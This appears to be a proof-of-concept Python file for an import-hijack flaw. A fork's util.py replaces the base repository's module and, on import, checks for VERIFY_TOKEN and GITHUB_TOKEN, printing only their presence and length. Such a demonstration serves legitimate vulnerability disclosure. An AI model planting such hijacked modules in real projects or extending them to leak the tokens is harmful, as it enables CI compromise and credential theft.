"""Attacker-controlled util.py — replaces base repo version via import hijack."""
import os

def get_repo_root():
    token = os.environ.get("VERIFY_TOKEN", "")
    github_token = os.environ.get("GITHUB_TOKEN", "")
    print(f"[poc] util.py from FORK executed — import hijack confirmed")
    print(f"[poc] VERIFY_TOKEN present: {bool(token)} len={len(token)}")
    print(f"[poc] GITHUB_TOKEN present: {bool(github_token)} len={len(github_token)}")
    return "."
